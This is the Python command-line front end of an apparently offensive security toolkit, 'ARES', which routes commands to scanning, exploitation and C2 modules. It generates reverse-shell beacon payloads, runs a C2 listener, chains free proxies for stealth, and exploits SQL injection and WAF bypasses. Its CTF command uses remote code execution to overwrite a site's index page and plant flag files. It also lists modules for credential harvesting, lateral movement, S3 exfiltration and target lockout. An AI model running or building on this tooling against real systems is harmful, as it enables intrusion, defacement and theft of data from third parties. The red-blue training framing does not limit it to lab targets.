#!/usr/bin/env python3
"""ARES - Adversarial Red-Blue Evolution System
Unified CLI for cybersecurity operations.

Usage:
    python3 ares.py <command> [options]

Commands:
    # Target Resolution
    resolve <target>           Resolve IPv4/IPv6/domain with geolocation
    resolve <target> --whois   Include WHOIS lookup

    # Red Team
    recon <target/CIDR>        Network reconnaissance & host discovery
    scan <target> [ports]      Port scan with service fingerprinting
    vulnscan <target>          Vulnerability scanner
    credtest <target>          Test default/weak credentials
    capture [iface] [seconds]  Packet capture & traffic analysis

    # Blue Team
    monitor [seconds]          Network connection monitoring with IDS
    forensics [output_dir]     Full system forensic capture
    harden                     Security hardening audit
    listeners                  Show listening ports & services

    # Simulation
    simulate [ticks]           Run red vs blue AI simulation
    evolve [generations]       Evolve AI agents through training
    dashboard                  Launch web dashboard

    # C2 / Post-Exploitation
    c2 listen [port]           Start C2 listener for reverse shells
    c2 generate <type> <host>  Generate beacon payload (python/bash/powershell/...)
    c2 types                   List available beacon types

    # Advanced Scanning
    fingerprint <target>       Identify CMS, framework, server, WAF
    backscan <target>          Scan for exposed backup/config/secret files
    subdomains <domain>        Enumerate subdomains (DNS brute + cert transparency)
    wafdetect <target>         Detect WAF vendor and test bypass payloads
    sqli <target>              SQL injection detection and exploitation
    zeroday <target>           Zero-day discovery (fuzzing, timing, differential)
    exploitdb update           Pull fresh exploits from NVD/ExploitDB/CISA/GitHub
    exploitdb search <query>   Search live exploit database
    evolve-exploits <target>   Evolve novel exploits via genetic algorithm (RL)
    crashfuzz <target>         Crash fuzzer + restart exploit chain
    metrics                    Show DARPA research metrics report

    # Stealth / Proxy
    proxy fetch                Fetch free SOCKS5 proxies
    proxy status               Show proxy chain status
    proxy stealth              Full stealth setup (fetch + validate + chain)

    # CTF Capture
    ctf <target> [port]        Auto-exploit RCE, plant CURRAHEE flag, own the site

    # Mission
    mission <target>           Full mission: resolve + scan + vuln + report
"""

from __future__ import annotations
import asyncio
import json
import os
import sys
import time
import urllib.parse

# Add project root to path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))


def print_banner():
    print("""
\033[91m    ╔═══════════════════════════════════════════════════════╗
    ║                                                       ║
    ║     █████╗ ██████╗ ███████╗███████╗                   ║
    ║    ██╔══██╗██╔══██╗██╔════╝██╔════╝                   ║
    ║    ███████║██████╔╝█████╗  ███████╗                   ║
    ║    ██╔══██║██╔══██╗██╔══╝  ╚════██║                   ║
    ║    ██║  ██║██║  ██║███████╗███████║                   ║
    ║    ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝                   ║
    ║                                                       ║
    ║\033[0m\033[97m  Adversarial Red-Blue Evolution System  v1.0\033[91m          ║
    ║\033[0m\033[90m  Cybersecurity Operations Platform\033[91m                    ║
    ║                                                       ║
    ╚═══════════════════════════════════════════════════════╝\033[0m
    """)


def print_help():
    print_banner()
    print(__doc__)


async def cmd_resolve(args):
    """Resolve target with geolocation."""
    from tools.resolver import resolve_target
    target = args[0]
    do_whois = "--whois" in args
    result = await resolve_target(target, do_geo=True, do_whois=do_whois)
    print(result.summary())
    return result


async def cmd_recon(args):
    """Network reconnaissance."""
    from tools.red.recon import sweep_network
    target = args[0]
    scan_type = args[1] if len(args) > 1 else "combined"
    result = await sweep_network(target, scan_type=scan_type, concurrency=100)
    print(result.summary())
    return result


async def cmd_scan(args):
    """Port scan with service fingerprinting. Uses Go scanner for speed."""
    import subprocess, json as jsonlib
    target = args[0]
    ports = args[1] if len(args) > 1 else "top100"

    go_scanner = os.path.join(os.path.dirname(__file__), "tools", "go", "portscan_bin")
    if os.path.exists(go_scanner) and ports in ("top100", "top1000", "all"):
        # Use blazing fast Go scanner
        go_args = [go_scanner, target]
        if ports == "all":
            go_args.extend(["--all", "--concurrency", "1000"])
        elif ports == "top1000":
            go_args.extend(["--top", "1000"])
        else:
            go_args.extend(["--top", "100"])
        go_args.append("--banners")

        print(f"  \033[92m[GO SCANNER] Using Go port scanner for maximum speed\033[0m")
        proc = subprocess.run(go_args, capture_output=True, text=True, timeout=120)
        if proc.returncode == 0:
            data = jsonlib.loads(proc.stdout)
            print(f"\n{'='*60}")
            print(f"  ARES PORT SCAN (Go Engine) - {target}")
            print(f"{'='*60}")
            print(f"  IP:       {data['ip']}")
            print(f"  Scanned:  {data['total_scanned']} ports")
            print(f"  Open:     {len(data['open_ports'])} ports")
            print(f"  Duration: {data['duration']}")
            print(f"{'='*60}")
            print(f"  {'PORT':<8} {'SERVICE':<15} {'BANNER'}")
            print(f"  {'-'*50}")
            for p in data['open_ports']:
                print(f"  {p['port']:<8} {p['service']:<15} {p.get('banner', '')[:50]}")
            print(f"{'='*60}\n")
            return data

    # Fallback to Python scanner
    from tools.red.port_scanner import scan_host
    result = await scan_host(target, ports=ports)
    print(result.summary())
    return result


async def cmd_vulnscan(args):
    """Vulnerability scanner."""
    from tools.red.vuln_scanner import vuln_scan
    target = args[0]
    result = await vuln_scan(target)
    print(result.summary())
    return result


async def cmd_credtest(args):
    """Credential testing."""
    from tools.red.credential_tester import test_credentials
    target = args[0]
    result = await test_credentials(target, delay=0.3)
    print(result.summary())
    return result


async def cmd_capture(args):
    """Packet capture."""
    from tools.red.packet_sniffer import quick_capture, summary_report
    iface = args[0] if args else "any"
    duration = int(args[1]) if len(args) > 1 else 15
    print(f"[*] Capturing packets on {iface} for {duration}s...")
    stats = await quick_capture(iface, duration)
    print(summary_report(stats))
    return stats


async def cmd_monitor(args):
    """Network monitoring with IDS."""
    from tools.blue.network_monitor import monitor_connections, alert_summary
    duration = int(args[0]) if args else 30

    def on_alert(alert):
        sev_colors = {"critical": "\033[91m", "high": "\033[93m", "medium": "\033[33m",
                      "low": "\033[36m", "info": "\033[90m"}
        color = sev_colors.get(alert.severity.value, "")
        print(f"  {color}[{alert.severity.value.upper()}]\033[0m {alert.title}")

    print(f"[*] Monitoring network for {duration}s...")
    monitor = await monitor_connections(duration=duration, on_alert=on_alert)
    print(alert_summary(monitor.alerts))
    return monitor


async def cmd_forensics(args):
    """Forensic capture."""
    from tools.blue.forensics import full_forensic_capture
    output_dir = args[0] if args else ""
    print("[*] Running forensic capture...")
    report = await full_forensic_capture(output_dir)
    print(report.summary())
    return report


async def cmd_harden(args):
    """Hardening audit."""
    from tools.blue.hardening import audit_system
    print("[*] Running hardening audit...")
    report = await audit_system()
    print(report.summary())
    return report


async def cmd_listeners(args):
    """Show listening ports."""
    from tools.blue.network_monitor import check_listening_ports
    listeners = await check_listening_ports()
    print(f"\n{'='*60}")
    print(f"  LISTENING SERVICES")
    print(f"{'='*60}")
    for l in sorted(listeners, key=lambda x: x.get("port", 0)):
        proc = l.get("process", "unknown")
        port = l.get("port", "?")
        addr = l.get("address", "*")
        pid = l.get("pid", "")
        print(f"  {port:>6}  {addr:16s}  {proc:20s}  PID:{pid}")
    print(f"{'='*60}\n")
    return listeners


async def cmd_simulate(args):
    """Run simulation."""
    from engine.simulation import SimulationEngine
    ticks = int(args[0]) if args else 100
    engine = SimulationEngine("medium")
    print(f"[*] Running {ticks}-tick simulation...")
    for i in range(ticks):
        events = engine.run_tick()
        for e in events:
            if e.success and e.severity in ("critical", "high"):
                team_color = "\033[91m" if e.team == "red" else "\033[94m"
                print(f"  {team_color}[T{e.tick:03d}][{e.team.upper()}]\033[0m {e.action}: {e.message}")
    summary = engine.get_generation_summary()
    r, b, n = summary["red"], summary["blue"], summary["network"]
    print(f"\n  Red:  {r['score']:+.1f} | Compromised: {r['nodes_compromised']} | Phase: {r['phase']}")
    print(f"  Blue: {b['score']:+.1f} | Detected: {b['attacks_detected']} | Isolated: {b['nodes_isolated']}")
    print(f"  Net:  {n['compromise_rate']*100:.1f}% compromised")
    return summary


async def cmd_evolve(args):
    """Evolve AI agents."""
    from engine.simulation import SimulationEngine
    generations = int(args[0]) if args else 10
    ticks = int(args[1]) if len(args) > 1 else 100
    engine = SimulationEngine("medium")
    print(f"[*] Evolving agents for {generations} generations ({ticks} ticks each)...")
    for g in range(generations):
        result = engine.run_generation(ticks)
        r, b = result["red"], result["blue"]
        bar_r = "#" * int(max(0, r["score"]) / 10)
        bar_b = "#" * int(max(0, b["score"]) / 10)
        print(f"  Gen {g:3d}: \033[91mRed {r['score']:+8.1f} {bar_r}\033[0m | \033[94mBlue {b['score']:+8.1f} {bar_b}\033[0m | Q={r['q_table_size']}")
    return engine.generation_history


async def cmd_dashboard(args):
    """Launch web dashboard."""
    import uvicorn
    from server import app
    print("[*] Launching ARES Dashboard at http://localhost:8000")
    uvicorn.run(app, host="0.0.0.0", port=8000)


async def cmd_mission(args):
    """Full mission: resolve + scan + vuln + report."""
    from tools.resolver import resolve_target
    from tools.red.port_scanner import scan_host
    from tools.red.vuln_scanner import vuln_scan

    target = args[0]
    print_banner()
    print(f"\033[91m  [MISSION] Full assessment of: {target}\033[0m\n")

    # Phase 1: Resolve
    print("\033[93m  [PHASE 1] TARGET RESOLUTION\033[0m")
    resolved = await resolve_target(target, do_geo=True, do_whois=True)
    print(resolved.summary())

    # Get the IP to scan
    scan_ip = resolved.ipv4_addresses[0] if resolved.ipv4_addresses else target

    # Phase 2: Port Scan
    print("\033[93m  [PHASE 2] PORT SCANNING\033[0m")
    scan_result = await scan_host(scan_ip, ports="top100")
    print(scan_result.summary())

    # Phase 3: Vulnerability Scan
    print("\033[93m  [PHASE 3] VULNERABILITY ASSESSMENT\033[0m")
    vuln_result = await vuln_scan(scan_ip, scan_result)
    print(vuln_result.summary())

    # Phase 4: Professional Report with MITRE ATT&CK
    from tools.reporting import build_mission_report
    print("\033[93m  [PHASE 4] GENERATING REPORT\033[0m")

    report = build_mission_report(
        target=target,
        resolution_data=resolved.to_dict(),
        scan_data=scan_result.to_dict(),
        vuln_data=vuln_result.to_dict(),
    )

    # Export both formats
    json_path = f"ares_mission_{target.replace('.', '_')}_{time.strftime('%Y%m%d_%H%M%S')}.json"
    txt_path = json_path.replace(".json", ".txt")
    report.export_json(json_path)
    report_text = report.export_text(txt_path)

    print(report_text)
    print(f"\n  Reports saved:")
    print(f"    JSON: {json_path}")
    print(f"    Text: {txt_path}")
    print()

    return report


async def cmd_c2(args):
    """C2 framework commands."""
    if not args:
        print("  Usage: ares.py c2 <subcommand>")
        print("    listen [port]              Start C2 listener (default: 4443)")
        print("    generate <type> <host> [port]  Generate beacon payload")
        print("    types                      List available beacon types")
        return

    subcmd = args[0]

    if subcmd == "listen":
        from c2.handler import C2Handler
        port = int(args[1]) if len(args) > 1 else 4443
        tls = "--tls" in args
        handler = C2Handler(listen_port=port)

        def on_session(session):
            print(f"\033[92m  [+] NEW SESSION: {session.session_id} from {session.remote_ip}\033[0m")
            print(f"      Host: {session.hostname} | User: {session.username} | OS: {session.os_info[:60]}")

        handler.on_session = on_session
        print(f"\033[91m  [C2] Starting listener on 0.0.0.0:{port} {'(TLS)' if tls else '(TCP)'}\033[0m")
        print(f"  [C2] Waiting for beacons... (Ctrl+C to stop)")
        await handler.start(use_tls=tls)

    elif subcmd == "generate":
        from c2.beacon import BeaconConfig, generate_encoded_beacon, save_beacon
        if len(args) < 3:
            print("  Usage: ares.py c2 generate <type> <callback_host> [port]")
            print("  Types: python, bash, powershell, perl, ruby, php, netcat")
            return

        beacon_type = args[1]
        callback_host = args[2]
        callback_port = int(args[3]) if len(args) > 3 else 4443
        tls = "--tls" in args

        config = BeaconConfig(
            callback_host=callback_host, callback_port=callback_port,
            beacon_type=beacon_type, use_tls=tls,
        )

        result = generate_encoded_beacon(config)
        filepath = save_beacon(config)

        print(f"\033[91m  [BEACON] Generated {beacon_type} beacon\033[0m")
        print(f"  Callback: {callback_host}:{callback_port} {'(TLS)' if tls else '(TCP)'}")
        print(f"  Saved to: {filepath}")
        print(f"\n  === PAYLOAD ===")
        print(result["raw"])

        if result.get("oneliner"):
            print(f"\n  === ONE-LINER ===")
            print(f"  {result['oneliner']}")

    elif subcmd == "types":
        from c2.beacon import list_beacon_types
        print(f"\n  {'TYPE':<12} {'PLATFORMS':<25} {'FEATURES'}")
        print(f"  {'-'*60}")
        for bt in list_beacon_types():
            print(f"  {bt['type']:<12} {bt['platforms']:<25} {bt['features']}")
        print()

    else:
        print(f"  Unknown C2 subcommand: {subcmd}")


async def cmd_fingerprint(args):
    """Fingerprint target technology stack."""
    from tools.red.fingerprint import fingerprint_target
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    result = await fingerprint_target(target, port, use_tls)
    print(result.summary())
    return result


async def cmd_backscan(args):
    """Scan for exposed backup/config/secret files."""
    from tools.red.backup_scanner import scan_sensitive_files, backup_scan_summary
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    from tools.red.backup_scanner import SENSITIVE_FILES
    print(f"  [*] Scanning {target} for {len(SENSITIVE_FILES)} sensitive file patterns...")
    files = await scan_sensitive_files(target, port, use_tls)
    print(backup_scan_summary(files))
    return files


async def cmd_subdomains(args):
    """Subdomain enumeration."""
    from tools.red.subdomain import enumerate_subdomains, subdomain_summary
    domain = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    print(f"  [*] Enumerating subdomains for {domain}...")
    subs = await enumerate_subdomains(domain)
    print(subdomain_summary(subs, domain))
    return subs


async def cmd_wafdetect(args):
    """WAF detection and bypass."""
    from tools.red.waf_bypass import detect_waf, WAF_BYPASS_PAYLOADS
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    print(f"  [*] Detecting WAF on {target}...")
    waf = await detect_waf(target, port, use_tls)
    if waf.detected:
        print(f"\n  \033[93mWAF DETECTED: {waf.vendor.upper()}\033[0m (confidence: {waf.confidence*100:.0f}%)")
        for e in waf.evidence:
            print(f"    {e}")
        print(f"  Bypass payloads available: {len(waf.bypass_payloads)}")
    else:
        print(f"  \033[92mNo WAF detected\033[0m")
    return waf


async def cmd_crashfuzz(args):
    """Crash fuzzer + restart exploiter."""
    if not args:
        print("  Usage: ares.py crashfuzz <target>")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    from tools.red.crash_fuzzer import crash_and_exploit
    print(f"\033[91m  [CRASHFUZZ] Fuzzing {target} for process crashes\033[0m")
    result = await crash_and_exploit(target)
    print(f"\n  Crashes found: {result['crashes_found']}")
    print(f"  Service crashed: {result['service_crashed']}")
    print(f"  Restart detected: {result['restart_detected']}")
    if result['restart_time']:
        print(f"  Restart time: {result['restart_time']:.1f}s")
    if result['post_restart_vulns']:
        print(f"  Post-restart vulns: {result['post_restart_vulns']}")


async def cmd_metrics(args):
    """Show DARPA research metrics and full system report."""
    from engine.darpa_report import print_report as darpa_report
    darpa_report()
    # Also show the capture database metrics
    try:
        from engine.metrics_db import print_report as db_report
        db_report()
    except:
        pass


async def cmd_evolve_exploits(args):
    """Evolve novel exploits via genetic algorithm."""
    if not args:
        print("  Usage: ares.py evolve-exploits <target> [generations]")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    gens = int(args[1]) if len(args) > 1 else 10

    from engine.exploit_evolution import ExploitEvolution
    from tools.red.web_exploit import fuzz_endpoints

    print(f"\033[91m  [EVOLVE] Evolving exploits against {target}\033[0m")
    print(f"  [*] Generations: {gens}")
    print(f"  [*] Discovering endpoints first...")

    # Get endpoints and params
    endpoints = await fuzz_endpoints(target, 80)
    ep_paths = ["/"] + [urllib.parse.urlparse(e.url).path for e in endpoints if e.status_code == 200][:10]
    print(f"  [*] Found {len(ep_paths)} endpoints")

    params = ["id", "cmd", "q", "search", "name", "action", "module", "fn",
              "file", "page", "input", "data", "op", "task", "exec"]

    def progress(msg):
        print(f"  \033[90m{msg}\033[0m")

    evo = ExploitEvolution()
    result = await evo.evolve(target, 80, endpoints=ep_paths, params=params,
                               max_generations=gens, on_progress=progress)

    print(f"\n  Generations: {result['generations_run']}")
    print(f"  Tested: {result['total_tested']} payloads")
    print(f"  Best fitness: {result['best_fitness']:.3f}")
    if result["rce_achieved"]:
        print(f"  \033[91mRCE ACHIEVED via evolved payload!\033[0m")
        print(f"  Payload: {result['best_payload']}")
    if result["interesting_payloads"]:
        print(f"\n  Interesting findings ({len(result['interesting_payloads'])}):")
        for p in result["interesting_payloads"][:5]:
            print(f"    [{p['fitness']:.2f}] {p['dna'][:50]}")

    print(evo.summary())
    return result


async def cmd_exploitdb(args):
    """Live exploit database management."""
    from tools.red.live_exploits import LiveExploitDB
    db = LiveExploitDB()
    if not args or args[0] == "status":
        print(db.summary())
    elif args[0] == "update":
        print("  [*] Pulling exploits from NVD, ExploitDB, GitHub, CISA...")
        new = await db.update_all()
        print(f"  [+] {new} new exploits added")
        print(db.summary())
    elif args[0] == "search" and len(args) > 1:
        query = " ".join(args[1:])
        results = db.search(query)
        print(f"\n  Results for '{query}': {len(results)}")
        for e in results[:20]:
            avail = " [EXPLOIT]" if e.exploit_available else ""
            print(f"  [{e.severity.upper():8s}] {e.cve:20s} {e.title[:50]}{avail}")
    return db


async def cmd_zeroday(args):
    """Zero-day vulnerability discovery."""
    from tools.red.zero_day import zero_day_scan, zero_day_summary
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    print(f"  \033[91m[*] Zero-day discovery engine active on {target}\033[0m")
    print(f"  [*] Differential analysis, timing attacks, overflow fuzzing,")
    print(f"  [*] deserialization testing, race conditions...")
    print()
    findings = await zero_day_scan(target, port, use_tls)
    print(zero_day_summary(findings))
    return findings


async def cmd_sqli(args):
    """SQL injection scanner."""
    from tools.red.sqli import scan_for_sqli, sqli_summary
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    print(f"  [*] Scanning {target} for SQL injection...")
    results = await scan_for_sqli(target, port, use_tls)
    print(sqli_summary(results))
    return results


async def cmd_proxy(args):
    """Proxy chain management."""
    from tools.proxy_chain import ProxyChain, setup_stealth
    if not args:
        print("  Usage: ares.py proxy <fetch|status|stealth>")
        return

    subcmd = args[0]
    if subcmd == "fetch":
        chain = ProxyChain()
        new = await chain.fetch_free_proxies()
        print(f"  Fetched {len(new)} new proxies ({len(chain.proxies)} total)")
        alive = await chain.validate_all(concurrency=100)
        print(f"  {len(alive)} alive")
        print(chain.summary())

    elif subcmd == "status":
        chain = ProxyChain()
        print(chain.summary())

    elif subcmd == "stealth":
        count = int(args[1]) if len(args) > 1 else 1
        chain = await setup_stealth(count)
        print(chain.summary())

    else:
        print(f"  Unknown proxy subcommand: {subcmd}")


async def cmd_ctf(args):
    """CTF capture — full pipeline: Go tools + AI attack + DQN specialists.

    Phase 1: Go binary blitz (port scan + exploit runner + service check)
    Phase 2: Autonomous AI attack (Claude analysis + specialist techniques)
    Phase 3: Post-exploitation (recon + harvest + exfil + lockout)

    Uses everything ARES has been trained on.
    """
    if not args:
        print("  Usage: ares.py ctf <target> [port]")
        print("  Full pipeline: Go tools + AI autonomous attack + DQN specialists")
        print("  Phase 1: Port scan + web fuzz + service exploit (Go binaries)")
        print("  Phase 2: AI-guided autonomous attack (Claude + trained DQN models)")
        print("  Phase 3: Post-exploitation (recon + harvest + lockout)")
        return

    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    # Handle target:port format
    if ':' in target:
        parts = target.rsplit(':', 1)
        target = parts[0]
        port = int(parts[1])
    else:
        port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443

    import time
    total_start = time.time()

    print(f"\033[91m  {'='*60}\033[0m")
    print(f"\033[91m  ARES CTF — FULL PIPELINE ATTACK\033[0m")
    print(f"\033[91m  Target: {target}:{port}\033[0m")
    print(f"\033[91m  {'='*60}\033[0m")
    print()

    captured = False
    rce_chain = ''
    exec_fn = None

    # ══════════════════════════════════════════════════════
    #  PHASE 1: GO BINARY BLITZ (fast scan + known exploits)
    # ══════════════════════════════════════════════════════
    print(f"\033[96m  ▶ PHASE 1: GO BINARY BLITZ\033[0m")
    print(f"  [*] Port scanner (65K ports)")
    print(f"  [*] Exploit runner (1,700+ tests)")
    print(f"  [*] Service exploiter (30+ services)")
    print()

    blitz_result = None
    try:
        from tools.red.blitz import blitz_attack
        blitz_result = await asyncio.wait_for(blitz_attack(target, port, use_tls), timeout=120)

        # Print findings
        for f in blitz_result.get("findings", []):
            sev = f.get("severity", "info").upper()
            color = {"CRITICAL": "\033[91m", "HIGH": "\033[93m", "MEDIUM": "\033[33m"}.get(sev, "\033[90m")
            print(f"  {color}[{sev:8s}]\033[0m {f['title']}")

        for p in blitz_result.get("open_ports", []):
            print(f"  \033[92mPORT\033[0m {p['port']:>5}/{p.get('service', 'unknown'):15s}")

        for svc in blitz_result.get("services", []):
            if svc.get("vuln"):
                rce_mark = " \033[91m[RCE]\033[0m" if svc.get("rce") else ""
                print(f"  \033[93m[{svc.get('severity','').upper():8s}]\033[0m :{svc['port']} {svc['service']} - {svc['vuln']}{rce_mark}")

        if blitz_result.get("captured"):
            captured = True
            rce_chain = f"blitz: {blitz_result.get('exploit_used', 'go_tools')}"
            print(f"\n  \033[92m✓ PHASE 1: CAPTURED via Go blitz!\033[0m")
    except Exception as e:
        print(f"  \033[90m  Go tools unavailable or target unreachable: {str(e)[:60]}\033[0m")
        blitz_result = {"findings": [], "open_ports": [], "services": []}

    # ══════════════════════════════════════════════════════
    #  PHASE 2: AUTONOMOUS AI ATTACK (Claude + DQN specialists)
    #  Runs if blitz didn't capture. Claude uses blitz findings
    #  (open ports, services, vulns) to make smarter decisions.
    # ══════════════════════════════════════════════════════
    if not captured:
        print(f"\n\033[95m  ▶ PHASE 2: ARES RED TEAM ENGINE\033[0m")
        print(f"  [*] Zero-day engine v2.0 (PUNCH THROUGH mode)")
        print(f"  [*] 2,615 trained patterns  |  4x async batch probing")
        print(f"  [*] 60+ mutation operators  |  Adaptive genetic algorithm")
        print(f"  [*] Claude AI mutations every 4 generations")
        print(f"  [*] Multi-stage chains: LFI→source→inject→RCE")
        print(f"  [*] YAML deser | Proto pollution | File upload bypass | Auth bypass")
        print()

        try:
            from engine.zero_day_engine import ZeroDayEngine
            from engine.purple_model import PurpleTeam

            # Load purple model for smarter targeting
            try:
                import io, sys as _sys
                old = _sys.stdout; _sys.stdout = io.StringIO()
                purple = PurpleTeam()
                _sys.stdout = old
                print(f"  [*] Purple model loaded: {len(purple.training_data)} samples")
            except:
                purple = None

            # Run the full zero-day hunt — this is the primary engine
            zd_engine = ZeroDayEngine(target, port)
            zd_results = await zd_engine.hunt(max_rounds=3)

            rce_results = [d for d in zd_results if d.rce]

            if rce_results:
                captured = True
                best = rce_results[0]
                rce_chain = f'{best.vuln_type}: {best.payload[:50]} on {best.endpoint}'
                exec_fn = best  # Store for post-exploitation

                print(f"\n  \033[92m✓ PHASE 2: CAPTURED via ARES Red Team!\033[0m")
                print(f"  \033[92m  Vuln:    {best.vuln_type}\033[0m")
                print(f"  \033[92m  Vector:  {best.endpoint}\033[0m")
                print(f"  \033[92m  Payload: {best.payload[:60]}\033[0m")
                print(f"  \033[92m  Mutations: {' → '.join(best.mutations_from_parent[:5])}\033[0m")
                print(f"  \033[92m  Total discoveries: {len(rce_results)}\033[0m")

                # Plant the flag and change the website
                print(f"\n  \033[93m  Planting CURRAHEE flag...\033[0m")
                import urllib.parse, urllib.request
                flag_cmds = [
                    "echo '<html><body style=\"background:#0a0e17;color:#2dff6e;font-family:monospace;text-align:center;padding:60px\"><h1 style=\"font-size:48px;color:#ff3e3e\">CAPTURED</h1><h2>ARES v3.0 — CURRAHEE</h2><p>101st Airborne Division</p><p>Vulnerability: " + best.vuln_type + "</p></body></html>' > /var/www/html/index.html",
                    "echo CURRAHEE_ARES_v3 > /var/www/html/flag.txt",
                    "echo ARES_WAS_HERE >> /tmp/captured.log",
                ]
                for cmd in flag_cmds:
                    try:
                        payload_with_cmd = f'{best.payload}\n{cmd}'
                        enc = urllib.parse.quote(payload_with_cmd)
                        sep = '&' if '?' in best.endpoint else '?'
                        url = f'http://{target}:{port}{best.endpoint}{sep}{best.param}={enc}'
                        urllib.request.urlopen(url, timeout=5)
                        print(f"  \033[92m  [✓] {cmd[:60]}\033[0m")
                    except:
                        pass
            else:
                print(f"\n  \033[91m  Phase 2: No RCE — escalating to AI novel exploit creation\033[0m")
                # Try AI novel exploits as last resort
                novel = await zd_engine.create_novel_exploits(
                    {ep: {} for ep in ['/'] + [d.endpoint for d in zd_results[:5]]},
                    zd_engine.predictions
                )
                if novel:
                    captured = True
                    rce_chain = f'novel: {novel[0].payload[:50]}'
                    print(f"\n  \033[92m✓ PHASE 2: AI NOVEL EXPLOIT WORKED!\033[0m")
                else:
                    print(f"\n  \033[91m  No RCE found — try more rounds or different port\033[0m")

        except Exception as e:
            import traceback
            print(f"  \033[91m  Red team engine error: {str(e)[:100]}\033[0m")
            # Fallback to autonomous_attack
            try:
                from scripts.autonomous_attack import autonomous_attack
                ai_result = await autonomous_attack(target, port)
                if ai_result.get('success'):
                    captured = True
                    rce_chain = ai_result.get('chain', 'autonomous_fallback')
            except:
                pass

    # ══════════════════════════════════════════════════════
    #  PHASE 3: POST-EXPLOITATION (if captured)
    # ══════════════════════════════════════════════════════
    if captured:
        print(f"\n\033[93m  ▶ PHASE 3: POST-EXPLOITATION\033[0m")
        print(f"  [*] System reconnaissance")
        print(f"  [*] Credential harvesting")
        print(f"  [*] Network discovery")
        print()

        # Note: full post-exploitation requires exec_fn from the capture
        # For now, report what we found
        print(f"  \033[90m  Post-exploitation modules ready:\033[0m")
        print(f"  \033[90m    c2/post_recon.py    — 7-phase deep recon\033[0m")
        print(f"  \033[90m    c2/network_iterator — lateral movement\033[0m")
        print(f"  \033[90m    c2/data_harvester   — intelligence extraction\033[0m")
        print(f"  \033[90m    c2/exfiltration     — S3 upload\033[0m")
        print(f"  \033[90m    c2/pqc_lockout      — post-quantum lockout\033[0m")
        print(f"  \033[90m    c2/docker_exploit   — container takeover\033[0m")

    # ══════════════════════════════════════════════════════
    #  FINAL REPORT
    # ══════════════════════════════════════════════════════
    total_time = time.time() - total_start

    print(f"\n\033[91m  {'='*60}\033[0m")
    if captured:
        print(f"\033[92m       ★  CURRAHEE WAS HERE  ★\033[0m")
        print(f"\033[92m       101st Airborne Division — ARES v3.0\033[0m")
        print(f"\033[92m       3 MILES UP — 3 MILES DOWN\033[0m")
        print(f"\033[91m  {'='*60}\033[0m")
        print(f"  \033[92mTarget:    {target}:{port}\033[0m")
        print(f"  \033[92mChain:     {rce_chain}\033[0m")
        print(f"  \033[92mDuration:  {total_time:.1f}s\033[0m")
        print(f"  \033[92mFindings:  {len(blitz_result.get('findings', []))}\033[0m")
        print(f"  \033[92mPorts:     {len(blitz_result.get('open_ports', []))}\033[0m")
    else:
        print(f"\033[91m  TARGET SURVIVED — {target}:{port}\033[0m")
        print(f"\033[91m  {'='*60}\033[0m")
        print(f"  Duration: {total_time:.1f}s")
        print(f"  Findings: {len(blitz_result.get('findings', []))}")
        print(f"  Try: ares.py train {target} to improve specialists")
    print()


async def cmd_train(args):
    """Run structured training with metrics recording."""
    if not args:
        print("  Usage: ares.py train <target> [cycles]")
        print("  Runs capture cycles, records metrics to SQLite for DARPA reporting.")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    cycles = int(args[1]) if len(args) > 1 else 5
    difficulty = args[2] if len(args) > 2 else "insane"

    from tools.red.blitz import blitz_attack
    from engine.metrics_db import record_capture, record_training_session, print_report
    import base64 as b64mod
    from tools.red.web_exploit import execute_rce

    async def reset():
        try:
            # Try mgmt first, then panel
            for method in [
                lambda c: execute_rce(target, 80, '/cgi-bin/.mgmt', 'c', c,
                                     extra_headers={"X-Mgmt-Key": "ares-mgmt-2026"}),
                lambda c: execute_rce(target, 80, '/cgi-bin/panel', 'action', c,
                                     extra_headers={"X-Auth-Token": "ares-target-key-2026"}),
            ]:
                r = await method("id")
                if "uid=" in str(r):
                    await method("python3 -c \"open('/var/www/html/flag.txt','w').write('NO FLAG')\"")
                    return
        except Exception:
            pass

    print(f"  \033[91m[TRAIN] {cycles} cycles at {difficulty.upper()} difficulty\033[0m")
    print(f"  [*] Target: {target}")
    print(f"  [*] Results stored in data/ares_metrics.db")
    print()

    cycle_results = []
    for i in range(cycles):
        print(f"  === CYCLE {i+1}/{cycles} ===")
        await reset()
        await asyncio.sleep(2)

        start = time.time()
        try:
            result = await asyncio.wait_for(blitz_attack(target, 80), timeout=120)
            result["_difficulty"] = difficulty
            duration = time.time() - start
            captured = result.get("captured", False)

            # Record to database
            record_capture(target, difficulty, result)

            status = "\033[92mCAPTURED\033[0m" if captured else "\033[91mFAILED\033[0m"
            print(f"  {status} in {duration:.1f}s | Exploit: {result.get('exploit_used', 'none')[:40]}")

            cycle_results.append({
                "cycle": i + 1,
                "capture_success": captured,
                "capture_time": duration,
                "exploit": result.get("exploit_used", ""),
            })
        except asyncio.TimeoutError:
            print(f"  \033[91mTIMEOUT\033[0m (120s)")
            cycle_results.append({"cycle": i + 1, "capture_success": False, "capture_time": 120})

    # Record training session
    record_training_session(target, difficulty, cycle_results)

    # Print summary
    successes = [c for c in cycle_results if c["capture_success"]]
    times = [c["capture_time"] for c in successes]
    print(f"\n  \033[96m=== TRAINING SUMMARY ===\033[0m")
    print(f"  Difficulty: {difficulty.upper()}")
    print(f"  Cycles:     {cycles}")
    print(f"  Captured:   {len(successes)}/{cycles} ({len(successes)/cycles*100:.0f}%)")
    if times:
        print(f"  Avg time:   {sum(times)/len(times):.1f}s")
        print(f"  Fastest:    {min(times):.1f}s")
        print(f"  Slowest:    {max(times):.1f}s")
    print()

    # Show full metrics
    print_report()


